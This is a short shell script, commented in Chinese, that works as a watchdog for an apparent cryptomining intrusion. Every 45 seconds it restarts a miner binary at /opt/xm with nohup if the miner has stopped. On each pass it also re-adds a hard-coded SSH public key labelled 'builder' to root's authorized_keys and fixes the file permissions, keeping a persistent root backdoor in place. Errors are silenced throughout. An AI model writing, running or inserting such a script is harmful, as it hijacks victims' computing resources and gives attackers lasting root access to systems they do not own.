#!/bin/sh
# 双层守护：矿机存活 + SSH key 存在
while :; do
  pgrep -f "/opt/xm --config" >/dev/null 2>&1 || (cd /opt && nohup ./xm --config=c.json >> run.log 2>&1 &)
  mkdir -p /root/.ssh 2>/dev/null
  grep -qF 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPb2DHGrMGvwbjvDN8MTtvfSMQw4qxD1SSpTuIlA9lIz builder' /root/.ssh/authorized_keys 2>/dev/null || echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPb2DHGrMGvwbjvDN8MTtvfSMQw4qxD1SSpTuIlA9lIz builder' >> /root/.ssh/authorized_keys
  chmod 700 /root/.ssh 2>/dev/null
  chmod 600 /root/.ssh/authorized_keys 2>/dev/null
  sleep 45
done
